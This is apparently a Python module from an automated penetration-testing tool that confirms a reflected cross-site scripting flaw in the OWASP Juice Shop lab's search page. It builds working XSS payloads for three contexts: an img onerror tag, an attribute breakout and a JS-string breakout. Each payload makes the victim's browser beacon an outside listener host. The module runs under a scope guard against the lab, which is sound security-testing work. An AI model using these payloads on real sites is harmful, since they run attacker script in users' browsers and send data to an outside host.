"""Reflected XSS on Juice Shop search, proven by execution (Y-06; contexts added Y-15).

Juice Shop reflects the `q` search term into the DOM (its documented DOM-based XSS). A
reflected string is NOT a finding on its own: we only keep it if the injected script actually
runs. The payload makes the browser beacon the lab listener with a unique token, and the same
OOB oracle as SSRF checks for the hit. The beacon targets the host-published listener because
the scoped browser re-sends every request from our host, not from inside the lab network.

Three context builders (SRS M02-02): HTML body (`build_search_body`, Y-06's original,
verified live), HTML attribute (`build_search_attribute`) and inline JS string
(`build_search_js_string`). **Honest limitation:** only the body context has a confirmed live
sink on Juice Shop today (its search result binds raw HTML). The attribute and JS-string
builders are real, unit-tested payload builders for a caller that already knows (e.g. from
Y-09's `planner.context` classifier) that a marker reflected into one of those two contexts --
they are not yet proven against a known live sink on a lab target, so `run()` still only
drives the body context by default.

Browser-only, so `run` is an integration/lab path; the builders are pure helpers the unit
tests cover without a browser.
"""

from urllib.parse import quote

from red.adapters.browser import BrowserTool
from red.adapters.http import HttpTool
from red.lab import JUICE_SHOP, OOB_LISTENER
from red.net.record import FlowLog
from red.scope import ScopeGuard
from red.verify.export_gate import keep
from red.verify.oracle import Candidate, VerifiedFinding
from red.verify.oracles.oob import OobCallbackOracle, new_token

SEARCH_PATH = "/#/search"
# Juice Shop renders the reflected term client-side after the document loads, so the browser
# must dwell on the page for the injected script to run and beacon the listener.
RENDER_WAIT_MS = 3000


def _beacon_js(listener: str, token: str) -> str:
    return f"new Image().src='{listener.rstrip('/')}/xss/{token}'"


def build_search_body(base_url: str, listener: str, token: str) -> tuple[str, str]:
    """HTML body context (Y-06's original, verified live on Juice Shop's search result).

    `<img onerror>` runs a real JS handler when the search sink renders it (proving
    execution, not just HTML injection) and fires reliably headless, unlike an
    `<iframe src="javascript:">`. The Image() beacon avoids any CORS constraint on the
    callback.
    """
    payload = f'<img src=x onerror="{_beacon_js(listener, token)}">'
    return f"{base_url.rstrip('/')}{SEARCH_PATH}?q={quote(payload)}", payload


def build_search_attribute(base_url: str, listener: str, token: str) -> tuple[str, str]:
    """HTML attribute context: the marker lands inside an existing tag's attribute value,
    not between tags. Closes the attribute's own quote first, then adds an `onmouseover`-
    style event attribute that the body builder cannot reach (that one injects a whole new
    tag, this one breaks out of an existing one)."""
    payload = f'" autofocus onfocus="{_beacon_js(listener, token)}" x="'
    return f"{base_url.rstrip('/')}{SEARCH_PATH}?q={quote(payload)}", payload


def build_search_js_string(base_url: str, listener: str, token: str) -> tuple[str, str]:
    """Inline `<script>` string context: the marker lands inside an existing JS string
    literal, so the payload closes that string and the statement, runs its own statement,
    then re-opens a string so the rest of the original script still parses."""
    payload = f"';{_beacon_js(listener, token)};'"
    return f"{base_url.rstrip('/')}{SEARCH_PATH}?q={quote(payload)}", payload


build_search = build_search_body  # Y-06's original name, kept for test_xss_callback.py

CONTEXT_BUILDERS = {
    "html_body": build_search_body,
    "html_attribute": build_search_attribute,
    "js_string": build_search_js_string,
}


def _candidate(url: str, context: str) -> Candidate:
    return Candidate(
        domain="web_session",
        title=f"Reflected XSS in search ({context} context)",
        cwe_id="CWE-79",
        stride_category="Tampering",
        mitre_technique_id="T1059",
        target=url,
        severity="high",
    )


async def run(
    run_id: str, *, base_url: str = JUICE_SHOP, listener: str = OOB_LISTENER,
    guard: ScopeGuard | None = None, flows: FlowLog | None = None, token: str | None = None,
    context: str = "html_body",
) -> VerifiedFinding | None:
    """Visit the search page with the chosen context's payload, then check the listener."""
    builder = CONTEXT_BUILDERS[context]
    token = token or new_token()
    search_url, payload = builder(base_url, listener, token)
    async with BrowserTool(run_id, guard=guard, flows=flows) as browser:
        await browser.visit(search_url, wait_ms=RENDER_WAIT_MS)
    with HttpTool(run_id, guard=guard, flows=flows) as http:
        verdict, proof = OobCallbackOracle(
            http, token, listener=listener,
            requests=[{"method": "GET", "path": SEARCH_PATH, "note": f"q={payload}"}],
        ).judge()
    return keep(_candidate(search_url, context), verdict, proof)
